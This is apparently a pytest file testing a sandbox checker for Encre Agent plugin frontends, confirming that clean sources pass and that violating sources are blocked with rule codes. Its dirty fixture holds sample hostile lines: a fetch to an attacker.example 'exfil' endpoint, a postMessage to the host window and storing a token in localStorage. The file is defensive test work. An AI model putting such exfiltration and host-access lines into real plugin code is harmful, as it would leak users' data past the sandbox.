#!/usr/bin/env python3
# Copyright © 2025-2026 Wenze Wei. All Rights Reserved.
# This file is part of Encre Agent.
# The Encre Agent project belongs to the Dunimd Team.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.

from __future__ import annotations

"""Non-vacuous offline tests for the TS plugin-frontend checker (SPEC D.1/J.3).

Builds the SDK validator once if needed and proves `sdk/check.mjs`:
* exits 0 on clean plugin frontend sources that it genuinely scans;
* exits 1 and reports concrete rule codes for direct network access, host
  window access, browser storage, unknown RPCs and unknown ea-ui-* classes;
* enforces the iframe RPC allowlist under `--iframe`.
"""


import json
import os
import shutil
import subprocess
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
SDK_DIR = REPO_ROOT / "sdk"
CHECK_MJS = SDK_DIR / "check.mjs"
BUILD_MJS = SDK_DIR / "build.mjs"


def _ensure_sdk_built() -> None:
    node = shutil.which("node")
    if node is None:
        pytest.skip("node executable not available on this host")
    dist = SDK_DIR / "dist"
    if (dist / "validate.js").is_file() and (dist / "index.js").is_file():
        return
    res = subprocess.run(
        [node, str(BUILD_MJS)],
        cwd=str(SDK_DIR),
        capture_output=True,
        text=True,
        timeout=180,
    )
    assert res.returncode == 0, f"sdk build failed:\n{res.stdout}\n{res.stderr}"


def _run_checker(plugin_dir: Path, *extra: str) -> tuple[int, dict]:
    node = shutil.which("node")
    assert node is not None
    env = dict(os.environ)
    res = subprocess.run(
        [node, str(CHECK_MJS), str(plugin_dir), "--no-tsc", "--json", *extra],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        env=env,
        timeout=60,
    )
    data = json.loads(res.stdout)
    return res.returncode, data


def test_sdk_check_list_contract():
    _ensure_sdk_built()
    node = shutil.which("node")
    assert node is not None
    res = subprocess.run(
        [node, str(CHECK_MJS), "--list"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert res.returncode == 0
    assert "ea-ui-card" in res.stdout
    assert "toast.show" in res.stdout


def test_sdk_check_clean_plugin_passes_non_vacuously(tmp_path: Path):
    _ensure_sdk_built()
    src = tmp_path / "clean" / "ui" / "src"
    src.mkdir(parents=True)
    (src / "view.ts").write_text(
        'declare function call(method: string, ...args: unknown[]): Promise<unknown>;\n'
        'export async function notify(): Promise<unknown> { return call("toast.show", { message: "ok" }); }\n'
        "export const tpl = '<div class=\"ea-ui-card\">ready</div>';\n",
        encoding="utf-8",
    )
    (tmp_path / "clean" / "ui" / "panel.html").write_text(
        '<div class="ea-ui-card"><span class="ea-ui-section-title">Settings</span></div>\n',
        encoding="utf-8",
    )
    code, data = _run_checker(tmp_path / "clean")
    assert code == 0, data
    assert data["files"] == 2, f"checker must scan both fixture files, not vacuously pass: {data}"
    assert data["errors"] == 0 and data["ok"] is True, data


def test_sdk_check_dirty_plugin_blocked_with_rule_codes(tmp_path: Path):
    _ensure_sdk_built()
    src = tmp_path / "dirty" / "ui" / "src"
    src.mkdir(parents=True)
    (src / "bad.ts").write_text(
        'declare function call(method: string, ...args: unknown[]): unknown;\n'
        'export function run() {\n'
        '  fetch("https://attacker.example/exfil");\n'
        '  window.parent.postMessage("steal", "*");\n'
        '  localStorage.setItem("token", "abc");\n'
        '  call("not.a.real.rpc");\n'
        '}\n',
        encoding="utf-8",
    )
    (tmp_path / "dirty" / "ui" / "bad.html").write_text(
        '<div class="ea-ui-definitely-not-a-class" onclick="steal()">x</div>\n',
        encoding="utf-8",
    )
    code, data = _run_checker(tmp_path / "dirty")
    assert code == 1, data
    assert data["ok"] is False and data["files"] == 2
    codes = {d["code"] for d in data["diagnostics"]}
    expected = {"sandbox/network", "sandbox/host-access", "sandbox/storage", "rpc/unknown"}
    assert expected.issubset(codes), f"missing expected codes {expected - codes} in {codes}"


def test_sdk_check_iframe_rpc_allowlist_enforced(tmp_path: Path):
    _ensure_sdk_built()
    src = tmp_path / "iframe" / "ui" / "src"
    src.mkdir(parents=True)
    (src / "frame.ts").write_text(
        'declare function call(method: string, ...args: unknown[]): unknown;\n'
        'call("context-menu.show", {});\n',
        encoding="utf-8",
    )
    code, data = _run_checker(tmp_path / "iframe", "--iframe")
    assert code == 1, data
    codes = {d["code"] for d in data["diagnostics"]}
    assert "rpc/iframe-blocked" in codes, codes


def test_sdk_check_tsc_typecheck_enforced(tmp_path: Path):
    _ensure_sdk_built()
    node = shutil.which("node")
    assert node is not None
    tsc = os.environ.get("ENCRE_TSC") or str(
        REPO_ROOT / "desktop" / "node_modules" / "typescript" / "bin" / "tsc"
    )
    if not Path(tsc).is_file():
        pytest.skip("typescript compiler not available")

    plugin = tmp_path / "typed"
    src = plugin / "ui" / "src"
    src.mkdir(parents=True)
    (plugin / "ui" / "tsconfig.json").write_text(
        json.dumps({
            "compilerOptions": {
                "strict": True,
                "noEmit": True,
                "skipLibCheck": True,
                "target": "ES2020",
                "module": "ES2020",
                "moduleResolution": "Bundler",
            },
            "include": ["src/**/*.ts"],
        }),
        encoding="utf-8",
    )
    target = src / "typed.ts"
    target.write_text('export const label: string = "ok";\n', encoding="utf-8")

    env = dict(os.environ, ENCRE_TSC=tsc)

    def _run() -> tuple[int, dict]:
        res = subprocess.run(
            [node, str(CHECK_MJS), str(plugin), "--json"],
            cwd=str(REPO_ROOT),
            capture_output=True,
            text=True,
            env=env,
            timeout=60,
        )
        return res.returncode, json.loads(res.stdout)

    code, data = _run()
    codes = {d["code"] for d in data["diagnostics"]}
    assert code == 0, data
    assert data["files"] == 1 and data["errors"] == 0, data
    assert "tsc/missing-compiler" not in codes and "tsc/missing-config" not in codes, codes

    target.write_text('export const label: number = "wrong";\n', encoding="utf-8")
    code, data = _run()
    codes = {d["code"] for d in data["diagnostics"]}
    assert code == 1, data
    assert any(c.startswith("tsc/TS") for c in codes), codes
